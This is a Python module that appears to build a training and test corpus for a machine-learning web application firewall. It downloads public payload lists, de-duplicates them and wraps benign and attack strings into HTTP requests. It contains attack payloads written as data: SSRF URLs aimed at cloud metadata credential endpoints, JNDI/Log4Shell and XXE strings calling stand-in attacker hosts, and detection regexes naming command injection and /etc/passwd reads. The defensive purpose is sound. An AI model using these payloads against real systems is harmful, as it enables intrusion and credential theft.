"""Multi-source WAF dataset downloader, de-collider, and HTTP envelope builder."""

from __future__ import annotations

from collections import defaultdict
import csv
import hashlib
import io
import json
from pathlib import Path
import random
import re
from urllib.parse import quote_plus

import httpx

from ai_waf.core.normalizer import normalize_text
from ai_waf.runtime.updater import atomic_download_rule
from ai_waf.training.datasets import (
    WAFSample,
    export_soup_alpaca_jsonl,
    fetch_missing_datasets,
    load_attack_dir,
    load_legacy_fwaf_dir,
)

ENRICHED_PUBLIC_URLS: dict[str, str] = {
    "http_params_csv": "https://raw.githubusercontent.com/morzeux/HttpParamsDataset/master/payload_full.csv",
    "hf_shengqin_csv": "https://huggingface.co/datasets/shengqin/web-attacks/resolve/main/all.csv",
    "csic_normal_http": "https://raw.githubusercontent.com/msudol/Web-Application-Attack-Datasets/master/OriginalDataSets/csic_2010/normalTrafficTraining.txt",
    "seclists_cmdi": "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/command-injection-commix.txt",
    "seclists_lfi": "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/LFI/LFI-Jhaddix.txt",
    "seclists_xss": "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/XSS/robot-friendly/XSS-Jhaddix.txt",
    "seclists_common_probes": "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt",
    "patt_sqli_auth2": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/SQL%20Injection/Intruder/Auth_Bypass2.txt",
    "patt_sqli_oracle": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/SQL%20Injection/Intruder/FUZZDB_Oracle.txt",
    "patt_sqli_mysql_time": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/SQL%20Injection/Intruder/FUZZDB_MySQL-WHERE_Time.txt",
    "patt_sqli_mssql_time": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/SQL%20Injection/Intruder/FUZZDB_MSSQL-WHERE_Time.txt",
    "patt_xss_mario": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XSS%20Injection/Intruders/MarioXSSVectors.txt",
    "patt_xss_jhaddix": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XSS%20Injection/Intruders/JHADDIX_XSS.txt",
    "patt_xss_detection": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XSS%20Injection/Intruders/XSSDetection.txt",
    "patt_xss_polyglots": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XSS%20Injection/Intruders/XSS_Polyglots.txt",
    "patt_xss_brutelogic": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XSS%20Injection/Intruders/BRUTELOGIC-XSS-STRINGS.txt",
    "patt_lfi_traversal": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/File%20Inclusion/Intruders/Traversal.txt",
    "patt_lfi_jhaddix": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/File%20Inclusion/Intruders/JHADDIX_LFI.txt",
    "patt_lfi_files": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/File%20Inclusion/Intruders/List_Of_File_To_Include.txt",
    "patt_lfi_deep": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Directory%20Traversal/Intruder/deep_traversal.txt",
    "patt_cmdi_exec": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Command%20Injection/Intruder/command_exec.txt",
    "patt_ssrf_cloud_md": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Server%20Side%20Request%20Forgery/SSRF-Cloud-Instances.md",
    "patt_ssrf_adv_md": "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Server%20Side%20Request%20Forgery/SSRF-Advanced-Exploitation.md",
}

_SHARED_ENDPOINTS: tuple[tuple[str, str, str], ...] = (
    ("/api/v1/search", "q", "query"),
    ("/api/v1/auth/login", "username", "username"),
    ("/api/v1/users/profile", "bio", "display_name"),
    ("/api/v1/comments", "post_id", "content"),
    ("/api/v1/webhooks/test", "url", "callback_url"),
    ("/api/v1/files/preview", "path", "file"),
    ("/api/v2/orders", "filter", "notes"),
    ("/api/v2/diagnostics/check", "target", "host"),
    ("/products/catalog", "category", "search"),
    ("/account/settings", "redirect", "theme"),
    ("/graphql", "operationName", "query"),
    ("/checkout/apply-coupon", "code", "coupon"),
)

_TYPED_COLLISION_RE = re.compile(
    r"(?:"
    r"union\s+(?:all\s+)?select|select\s+.+\s+from\s+|information_schema|sleep\s*\(|benchmark\s*\(|waitfor\s+delay|"
    r"extractvalue\s*\(|updatexml\s*\(|\bor\b\s+['\"]?\d+['\"]?\s*=\s*['\"]?\d+"
    r"|<script|<svg|<img\b[^>]*onerror|javascript:|onload\s*=|onerror\s*=|onmouseover\s*=|alert\s*\(|prompt\s*\(|confirm\s*\("
    r"|\.\./|\.\.\\|/etc/passwd|/etc/shadow|win\.ini|boot\.ini|php://filter|file:///"
    r"|;\s*(?:cat|ls|id|whoami|uname|curl|wget|nc|bash|sh)\b|\|\|\s*(?:id|whoami|cat)\b|`[^`]+`|\$\([^)]+\)"
    r"|169\.254\.169\.254|metadata\.google\.internal|100\.100\.100\.200|gopher://|dict://|ldap://"
    r")",
    re.IGNORECASE,
)

_SENSITIVE_PROBE_RE = re.compile(
    r"(?:^\.(?:env|git|svn|hg|htaccess|htpasswd|aws|ssh|docker|bash_history|npmrc)|"
    r"wp-config|wp-admin|xmlrpc\.php|phpmyadmin|adminer|phpinfo|server-status|actuator|"
    r"web\.config|backup|\.bak$|\.sql$|\.tar\.gz$|id_rsa|shadow|passwd|\.kube|swagger|api-docs)",
    re.IGNORECASE,
)


def _stable_hash_int(value: str) -> int:
    return int.from_bytes(hashlib.blake2b(value.encode("utf-8", errors="replace"), digest_size=8).digest(), "big")


def parse_raw_http_requests(raw_text: str, max_requests: int = 10000) -> list[str]:
    """Parse multi-line raw HTTP/1.x traffic (e.g., CSIC 2010) into unified [METHOD]/[URI]/[BODY] strings."""
    lines = raw_text.replace("\r\n", "\n").split("\n")
    idx = 0
    total = len(lines)
    parsed: list[str] = []
    while idx < total and len(parsed) < max_requests:
        line = lines[idx].strip()
        if line.startswith(("GET ", "POST ", "PUT ", "DELETE ", "PATCH ")) and " HTTP/" in line:
            parts = line.split(" ")
            method = parts[0].upper()
            raw_target = parts[1]
            if raw_target.startswith(("http://", "https://")):
                slash = raw_target.find("/", raw_target.find("://") + 3)
                uri = raw_target[slash:] if slash != -1 else "/"
            else:
                uri = raw_target
            idx += 1
            content_len = 0
            while idx < total and lines[idx].strip() != "":
                hdr = lines[idx].strip()
                if hdr.lower().startswith("content-length:"):
                    try:
                        content_len = int(hdr.split(":", 1)[1].strip())
                    except ValueError:
                        content_len = 0
                idx += 1
            while idx < total and lines[idx].strip() == "" and content_len > 0:
                idx += 1
            body = ""
            if content_len > 0 and idx < total:
                body = lines[idx].strip()
                idx += 1
            parsed.append(f"[METHOD] {method} [URI] {normalize_text(uri)} [BODY] {normalize_text(body)}")
        else:
            idx += 1
    return parsed


def wrap_payload_in_http_context(payload: str, seed_salt: str = "") -> str:
    """Deterministically wrap a single payload into a realistic GET/POST/PUT/PATCH/DELETE HTTP envelope."""
    cleaned = payload.strip()
    if cleaned.startswith("[METHOD] "):
        return cleaned

    h = _stable_hash_int(f"{seed_salt}:{cleaned}")
    path, query_param, body_field = _SHARED_ENDPOINTS[h % len(_SHARED_ENDPOINTS)]
    mode = (h >> 8) % 100

    if mode < 30:
        # Raw path or direct query URI
        uri = cleaned if cleaned.startswith("/") else f"/{cleaned}"
        return f"[METHOD] GET [URI] {normalize_text(uri)} [BODY] "
    if mode < 52:
        # Realistic parameterized GET request
        return f"[METHOD] GET [URI] {path}?{query_param}={normalize_text(cleaned)}&page=1 [BODY] "
    if mode < 76:
        # POST application/json body
        body_obj = {body_field: normalize_text(cleaned), "client": "web-app", "version": 2}
        return f"[METHOD] POST [URI] {path} [BODY] {json.dumps(body_obj, ensure_ascii=False)}"
    if mode < 90:
        # POST application/x-www-form-urlencoded body
        encoded_val = normalize_text(quote_plus(cleaned))
        return f"[METHOD] POST [URI] {path} [BODY] {body_field}={encoded_val}&submit=1"
    if mode < 96:
        # PUT/PATCH JSON update
        method = "PUT" if (h & 1) == 0 else "PATCH"
        body_obj = {"id": (h % 9000) + 100, body_field: normalize_text(cleaned)}
        return f"[METHOD] {method} [URI] {path} [BODY] {json.dumps(body_obj, ensure_ascii=False)}"
    return f"[METHOD] DELETE [URI] {path}?{query_param}={normalize_text(cleaned)} [BODY] "


def _generate_diverse_ssrf_payloads(existing_seeds: list[str]) -> list[str]:
    """Synthesize diverse, non-overlapping internal/cloud/scheme SSRF payloads."""
    out: list[str] = list(existing_seeds)
    internal_hosts = [
        "169.254.169.254",
        "169.254.170.2",
        "fd00:ec2::254",
        "metadata.google.internal",
        "metadata.goog",
        "100.100.100.200",
        "192.0.0.192",
        "127.0.0.1",
        "127.0.0.53",
        "127.1",
        "0.0.0.0",
        "0177.0.0.1",
        "0x7f000001",
        "2130706433",
        "[::1]",
        "[::ffff:127.0.0.1]",
        "[0:0:0:0:0:ffff:169.254.169.254]",
        "localhost",
        "127.0.0.1.nip.io",
        "169.254.169.254.sslip.io",
        "host.docker.internal",
        "kubernetes.default.svc",
        "kubernetes.default.svc.cluster.local",
        "10.0.0.1",
        "10.96.0.1",
        "172.16.0.1",
        "172.17.0.2",
        "192.168.1.1",
        "192.168.0.10",
    ]
    internal_paths = [
        "/latest/meta-data/",
        "/latest/meta-data/iam/security-credentials/",
        "/latest/meta-data/iam/security-credentials/admin-role",
        "/latest/user-data",
        "/latest/api/token",
        "/latest/dynamic/instance-identity/document",
        "/computeMetadata/v1/instance/service-accounts/default/token",
        "/computeMetadata/v1/project/project-id",
        "/metadata/instance?api-version=2021-02-01",
        "/metadata/identity/oauth2/token?api-version=2018-02-01",
        "/latest/meta-data/ram/security-credentials/",
        "/opc/v2/instance/",
        "/v1/kv/ secret",
        "/version",
        "/pods",
        "/containers/json",
        "/admin",
        "/internal/metrics",
        "/actuator/env",
        "/_cluster/health",
        "/api/v1/namespaces/kube-system/secrets",
    ]
    ports = ["", ":80", ":8080", ":6379", ":9200", ":2375", ":2379", ":8500", ":10250", ":11211", ":5432", ":27017"]
    for h_idx, host in enumerate(internal_hosts):
        for p_idx, mpath in enumerate(internal_paths):
            port = ports[(h_idx + p_idx) % len(ports)]
            scheme = "http" if (h_idx + p_idx) % 5 != 0 else "https"
            out.append(f"{scheme}://{host}{port}{mpath}")

    alt_schemes = [
        "file:///etc/passwd",
        "file:///etc/hosts",
        "file:///proc/self/environ",
        "file:///proc/self/cmdline",
        "file:///var/run/secrets/kubernetes.io/serviceaccount/token",
        "file:///c:/windows/win.ini",
        "dict://127.0.0.1:6379/INFO",
        "dict://127.0.0.1:6379/CONFIG:GET:*",
        "dict://127.0.0.1:11211/stats",
        "gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a",
        "gopher://127.0.0.1:25/_MAIL%20FROM:<attacker@example.com>",
        "gopher://127.0.0.1:9000/_%01%01%00%01%00%08%00%00",
        "ldap://127.0.0.1:389/%0astats%0aquit",
        "tftp://10.0.0.5:69/boot.cfg",
        "jar:http://127.0.0.1:8080/internal.jar!/META-INF/MANIFEST.MF",
        "netdoc:///etc/passwd",
    ]
    redirect_wrappers = [
        "https://trusted.example.com@169.254.169.254/latest/meta-data/",
        "http://127.0.0.1#@trusted.example.com/",
        "http://trusted.example.com.127.0.0.1.nip.io/admin",
    ]
    for item in alt_schemes + redirect_wrappers:
        for param in ("url", "webhook", "avatar", "dest", "callback", "proxy", "feed", "import_url", "next", "target"):
            out.append(f"{item}" if param == "url" else f"/?{param}={item}")

    # Expand distinct internal port/service/cloud combinations to ensure >= 2,600 unique SSRF targets
    for subnet_b in range(16, 32):
        for host_d in range(1, 45):
            svc_path = internal_paths[(subnet_b + host_d) % len(internal_paths)]
            svc_port = ports[(subnet_b * 3 + host_d) % len(ports)]
            out.append(f"http://172.{subnet_b}.0.{host_d}{svc_port}{svc_path}")
    for host_c in range(0, 30):
        for host_d in range(1, 45):
            svc_path = internal_paths[(host_c + host_d) % len(internal_paths)]
            svc_port = ports[(host_c + host_d * 2) % len(ports)]
            out.append(f"http://10.0.{host_c}.{host_d}{svc_port}{svc_path}")
    for host_d in range(2, 250):
        svc_path = internal_paths[host_d % len(internal_paths)]
        out.append(f"http://192.168.1.{host_d}:8080{svc_path}")

    return out


def _generate_other_web_attacks(probe_words: list[str], decollided_fwaf_bad: list[str]) -> list[str]:
    """Build non-colliding generic attack / recon / SSTI / XXE / Log4Shell / NoSQLi corpus for badqueries."""
    out: list[str] = list(decollided_fwaf_bad)
    probe_prefixes = ("", "/admin", "/app", "/api", "/v1", "/v2", "/portal", "/backend", "/cms", "/internal", "/dev")
    for idx, word in enumerate(probe_words):
        clean = word.strip().lstrip("/")
        if clean and _SENSITIVE_PROBE_RE.search(clean) and not _TYPED_COLLISION_RE.search(clean):
            pref = probe_prefixes[idx % len(probe_prefixes)]
            out.append(f"{pref}/{clean}")

    ssti_xxe_jndi_seeds = [
        "{{7*7}}",
        "${7*7}",
        "<%= 7*7 %>",
        "#{7*7}",
        "{{config.items()}}",
        "{{self.__init__.__globals__.__builtins__}}",
        "${jndi:ldap://evil.example.test:1389/Exploit}",
        "${jndi:rmi://attacker.example.test/obj}",
        "${${lower:j}ndi:${lower:l}dap://evil.test/x}",
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.test/dtd">]><foo>&xxe;</foo>',
        '{"$ne": null}',
        '{"$gt": ""}',
        '{"$where": "this.credits > this.debits"}',
        '{"__proto__": {"isAdmin": true}}',
        '{"constructor": {"prototype": {"polluted": true}}}',
        "%0d%0aSet-Cookie:%20session=hijacked",
        "%0d%0aLocation:%20https://evil.example.test",
    ]
    out.extend(ssti_xxe_jndi_seeds)
    return out


def _generate_hard_negative_benign_requests(real_benign_phrases: list[str]) -> list[str]:
    """Wrap unique real benign phrases plus curated edge cases into REST JSON, GraphQL, webhook, and search requests."""
    requests_out: list[str] = []

    curated_edge_phrases = [
        "how to select a dining table for 6 people",
        "union station train schedule from prague to brno",
        "where to buy organic coffee beans online",
        "python script tutorial for beginners",
        "update billing address and payment method",
        "delete old notifications from inbox",
        "ping pong table dimensions and rules",
        "curl hair care routine for dry hair",
        "cat food comparison wet vs dry",
        "windows 11 display settings resolution",
        "rock 'n' roll hall of fame 2026 nominees",
        "O'Reilly books on distributed systems & architecture",
        "C++20 std::format & ranges overview (part 1/3)",
        "math homework help: solve 2x + 5 = 15",
        "waiting for delivery... order #48291",
        "česká klávesnice a diakritika v Linuxu",
        "přehled objednávek za období 2025--2026",
        "best restaurants near Wenceslas Square; open late!",
    ]
    public_domains = (
        "https://github.com",
        "https://hooks.slack.com/services",
        "https://api.stripe.com/v1",
        "https://images.unsplash.com",
        "https://cdn.jsdelivr.net/npm",
        "https://docs.python.org/3",
        "https://www.postgresql.org/docs",
        "https://discord.com/api/webhooks",
    )

    unique_phrases: list[str] = []
    seen_p: set[str] = set()
    for p in curated_edge_phrases + real_benign_phrases:
        cp = normalize_text(p).strip()
        if 3 <= len(cp) <= 180 and cp.lower() not in seen_p:
            seen_p.add(cp.lower())
            unique_phrases.append(cp)
            if len(unique_phrases) >= 1200:
                break

    for idx, phrase in enumerate(unique_phrases):
        path, q_param, b_field = _SHARED_ENDPOINTS[idx % len(_SHARED_ENDPOINTS)]
        ext_base = public_domains[idx % len(public_domains)]
        slug = re.sub(r"[^a-zA-Z0-9_-]+", "-", phrase).strip("-")[:40] or f"item-{idx}"
        variant = idx % 5
        if variant == 0:
            body = {"username": f"{slug.lower()}@example.org", b_field: phrase, "remember_me": idx % 2 == 0}
            requests_out.append(f"[METHOD] POST [URI] {path} [BODY] {json.dumps(body, ensure_ascii=False)}")
        elif variant == 1:
            webhook_body = {
                "callback_url": f"{ext_base}/{slug}",
                "description": phrase,
                "events": ["order.created", "payment.succeeded"],
            }
            requests_out.append(
                f"[METHOD] POST [URI] /api/v1/webhooks/test [BODY] {json.dumps(webhook_body, ensure_ascii=False)}"
            )
        elif variant == 2:
            gql_body = {
                "operationName": "SearchCatalog",
                "query": "query SearchCatalog($q: String!, $first: Int!) { search(query: $q, first: $first) { id title } }",
                "variables": {"q": phrase, "first": 20},
            }
            requests_out.append(f"[METHOD] POST [URI] /graphql [BODY] {json.dumps(gql_body, ensure_ascii=False)}")
        elif variant == 3:
            method = "PUT" if idx % 2 == 0 else "PATCH"
            put_body = {"id": idx + 100, b_field: phrase, "website": f"{ext_base}/{slug}"}
            requests_out.append(f"[METHOD] {method} [URI] {path} [BODY] {json.dumps(put_body, ensure_ascii=False)}")
        else:
            requests_out.append(f"[METHOD] GET [URI] {path}?{q_param}={quote_plus(phrase)}&page={(idx % 10) + 1} [BODY] ")

    return requests_out


def fetch_enriched_raw_sources(
    raw_dir: Path,
    client: httpx.Client | None = None,
    timeout: float = 45.0,
) -> dict[str, Path]:
    """Atomically download multi-source public WAF datasets into raw_dir."""
    raw_dir.mkdir(parents=True, exist_ok=True)
    owns_client = client is None
    active_client = client if client is not None else httpx.Client(timeout=timeout, follow_redirects=True)
    fetched: dict[str, Path] = {}
    try:
        for key, url in ENRICHED_PUBLIC_URLS.items():
            ext = ".csv" if url.endswith(".csv") else (".md" if url.endswith(".md") else ".txt")
            dest = raw_dir / f"{key}{ext}"
            if dest.is_file() and dest.stat().st_size > 0:
                fetched[key] = dest
                continue
            if atomic_download_rule(url, dest, timeout=timeout, client=active_client):
                fetched[key] = dest
    finally:
        if owns_client:
            active_client.close()
    return fetched


def _read_lines_if_exists(path: Path | None) -> list[str]:
    if path is None or not path.is_file():
        return []
    return [
        ln.strip()
        for ln in path.read_text(encoding="utf-8", errors="replace").splitlines()
        if ln.strip() and not ln.lstrip().startswith("#")
    ]


def build_enriched_waf_corpus(
    data_dir: Path = Path("data"),
    train_per_attack_class: int = 2200,
    train_benign_count: int = 3000,
    test_per_class: int = 150,
    seed: int = 42,
    client: httpx.Client | None = None,
) -> dict[str, Path]:
    """Build a balanced, de-collided, zero-leakage multi-method HTTP WAF corpus and export train/test JSONL."""
    fetch_missing_datasets(data_dir=data_dir, client=client)
    raw_dir = data_dir / "raw_enriched"
    fetched = fetch_enriched_raw_sources(raw_dir=raw_dir, client=client)

    raw_pools: dict[str, list[str]] = defaultdict(list)

    # 1. Existing base datasets
    for sample in load_legacy_fwaf_dir(data_dir / "fwaf-dataset"):
        if sample.label == "goodqueries":
            raw_pools["goodqueries"].append(sample.text)
        elif sample.label == "badqueries" and not _TYPED_COLLISION_RE.search(normalize_text(sample.text)):
            raw_pools["badqueries"].append(sample.text)

    for sample in load_attack_dir(data_dir / "attack-datasets"):
        if sample.label in {"sqli", "xss", "lfi", "cmdi", "ssrf"}:
            raw_pools[sample.label].append(sample.text)

    # 2. HttpParamsDataset CSV (31k rows)
    http_norm_phrases: list[str] = []
    if "http_params_csv" in fetched:
        reader = csv.DictReader(io.StringIO(fetched["http_params_csv"].read_text(encoding="utf-8", errors="replace")))
        type_map = {"norm": "goodqueries", "sqli": "sqli", "xss": "xss", "path-traversal": "lfi", "cmdi": "cmdi"}
        for row in reader:
            atk = (row.get("attack_type") or "").strip().lower()
            payload = (row.get("payload") or "").strip()
            payload = re.sub(
                r'",\d+,(?:cmdi|sqli|xss|path-traversal|norm),(?:anom|norm).*$',
                "",
                payload,
            ).strip()
            if payload and atk in type_map:
                if atk == "norm" and len(http_norm_phrases) < 1500:
                    http_norm_phrases.append(payload)
                else:
                    raw_pools[type_map[atk]].append(payload)

    # 3. Hugging Face shengqin/web-attacks CSV (53.9k rows)
    if "hf_shengqin_csv" in fetched:
        reader = csv.DictReader(io.StringIO(fetched["hf_shengqin_csv"].read_text(encoding="utf-8", errors="replace")))
        lbl_map = {"normal": "goodqueries", "SQLi": "sqli", "XSS": "xss"}
        for row in reader:
            lbl = (row.get("text_label") or "").strip()
            payload = (row.get("Payload") or "").strip()
            if payload and lbl in lbl_map:
                raw_pools[lbl_map[lbl]].append(payload)

    # 4. CSIC 2010 full raw HTTP GET + POST benign requests
    if "csic_normal_http" in fetched:
        csic_reqs = parse_raw_http_requests(
            fetched["csic_normal_http"].read_text(encoding="utf-8", errors="replace"),
            max_requests=8000,
        )
        raw_pools["goodqueries"].extend(csic_reqs)

    # 5. SecLists + PayloadsAllTheThings attack suites
    for sqli_key in ("patt_sqli_auth2", "patt_sqli_oracle", "patt_sqli_mysql_time", "patt_sqli_mssql_time"):
        raw_pools["sqli"].extend(_read_lines_if_exists(fetched.get(sqli_key)))
    for xss_key in (
        "seclists_xss",
        "patt_xss_mario",
        "patt_xss_jhaddix",
        "patt_xss_detection",
        "patt_xss_polyglots",
        "patt_xss_brutelogic",
    ):
        raw_pools["xss"].extend(_read_lines_if_exists(fetched.get(xss_key)))
    for lfi_key in ("seclists_lfi", "patt_lfi_traversal", "patt_lfi_jhaddix", "patt_lfi_files", "patt_lfi_deep"):
        raw_pools["lfi"].extend(_read_lines_if_exists(fetched.get(lfi_key)))
    for cmdi_key in ("seclists_cmdi", "patt_cmdi_exec"):
        raw_pools["cmdi"].extend(_read_lines_if_exists(fetched.get(cmdi_key)))

    # 6. SSRF extraction from PayloadsAllTheThings markdowns + internal target synthesis
    ssrf_md_seeds: list[str] = list(raw_pools["ssrf"])
    for md_key in ("patt_ssrf_cloud_md", "patt_ssrf_adv_md"):
        md_path = fetched.get(md_key)
        if md_path and md_path.is_file():
            extracted = re.findall(
                r"(?:http|https|gopher|dict|file|ldap|tftp)://[^\s`\"'<>)\]]+",
                md_path.read_text(encoding="utf-8", errors="replace"),
            )
            for candidate in extracted:
                low = candidate.lower()
                if not any(pub in low for pub in ("github.com", "amazon.com", "google.com/search", "microsoft.com", "owasp.org")):
                    ssrf_md_seeds.append(candidate)
    raw_pools["ssrf"] = _generate_diverse_ssrf_payloads(ssrf_md_seeds)

    # 7. De-collided generic web attacks / scanner probes + hard-negative benign requests
    raw_pools["badqueries"] = _generate_other_web_attacks(
        _read_lines_if_exists(fetched.get("seclists_common_probes")),
        raw_pools["badqueries"],
    )
    hard_benign = _generate_hard_negative_benign_requests(http_norm_phrases)

    # 8. Global payload-level deduplication BEFORE wrapping/splitting (zero train/test leakage!)
    global_seen: set[str] = {normalize_text(p).strip().lower() for p in http_norm_phrases if p.strip()}
    priority_order = ("sqli", "xss", "lfi", "cmdi", "ssrf", "badqueries", "goodqueries")
    deduped_envelopes: dict[str, list[WAFSample]] = defaultdict(list)

    # Always prioritize hard-negative structured benign HTTP requests first inside goodqueries
    for req in hard_benign:
        fp = normalize_text(req).strip().lower()
        if len(fp) >= 4 and fp not in global_seen:
            global_seen.add(fp)
            deduped_envelopes["goodqueries"].append(WAFSample(text=req[:600], label="goodqueries", source="hard_benign"))

    rng = random.Random(seed)
    for label in priority_order:
        candidates = list(raw_pools[label])
        rng.shuffle(candidates)
        for item in candidates:
            norm_fp = normalize_text(item).strip().lower()
            if len(norm_fp) < 2 or norm_fp in global_seen:
                continue
            global_seen.add(norm_fp)
            wrapped = wrap_payload_in_http_context(item, seed_salt=label)[:600]
            wrap_fp = wrapped.strip().lower()
            if wrap_fp in global_seen:
                continue
            global_seen.add(wrap_fp)
            deduped_envelopes[label].append(WAFSample(text=wrapped, label=label, source="enriched"))
            target_cap = (train_benign_count if label == "goodqueries" else train_per_attack_class) + test_per_class + 200
            if len(deduped_envelopes[label]) >= target_cap:
                break

    # 9. Disjoint train vs held-out benchmark test split
    train_samples: list[WAFSample] = []
    test_samples: list[WAFSample] = []
    for label in sorted(deduped_envelopes.keys()):
        bucket = list(deduped_envelopes[label])
        # Keep hard_benign distributed across both test (15%) and train (85%)
        rng.shuffle(bucket)
        actual_test = min(test_per_class, max(1, len(bucket) // 6))
        test_slice = bucket[:actual_test]
        train_max = train_benign_count if label == "goodqueries" else train_per_attack_class
        train_slice = bucket[actual_test : actual_test + train_max]
        test_samples.extend(test_slice)
        train_samples.extend(train_slice)

    rng.shuffle(train_samples)
    rng.shuffle(test_samples)

    curated_train_path = data_dir / "curated_train.jsonl"
    eval_test_path = data_dir / "waf_eval_test.jsonl"
    soup_train_path = data_dir / "soup_train.jsonl"

    curated_train_path.write_text(
        "\n".join(
            json.dumps({"text": s.text, "label": s.label, "source": s.source}, ensure_ascii=False)
            for s in train_samples
        )
        + "\n",
        encoding="utf-8",
        newline="\n",
    )
    eval_test_path.write_text(
        "\n".join(
            json.dumps({"text": s.text, "label": s.label, "source": s.source}, ensure_ascii=False)
            for s in test_samples
        )
        + "\n",
        encoding="utf-8",
        newline="\n",
    )
    export_soup_alpaca_jsonl(
        train_samples,
        output_path=soup_train_path,
        max_per_class=None,
        seed=seed,
        shuffle=True,
        input_format="unified",
        max_input_chars=600,
    )
    return {
        "curated_train": curated_train_path,
        "eval_test": eval_test_path,
        "soup_train": soup_train_path,
    }
